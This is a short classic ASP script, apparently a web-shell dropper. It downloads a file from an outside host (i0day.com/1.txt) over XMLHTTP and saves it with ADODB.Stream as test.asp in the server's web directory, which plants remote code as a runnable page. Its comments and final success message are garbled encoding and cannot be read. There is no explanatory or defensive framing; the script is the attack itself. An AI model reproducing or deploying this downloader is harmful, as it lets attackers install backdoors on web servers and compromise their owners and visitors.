<%

Set xPost = CreateObject("Microsoft.XMLHTTP")

xPost.Open "GET","http://www.i0day.com/1.txt",False //ϵĵַ ҲǴ

xPost.Send()

Set sGet = CreateObject("ADODB.Stream")

sGet.Mode = 3

sGet.Type = 1

sGet.Open()

sGet.Write(xPost.responseBody)

sGet.SaveToFile Server.MapPath("test.asp"),2 //ڸĿ¼ɵļ

set sGet = nothing

set sPOST = nothing

response.Write("ļɹ")

%>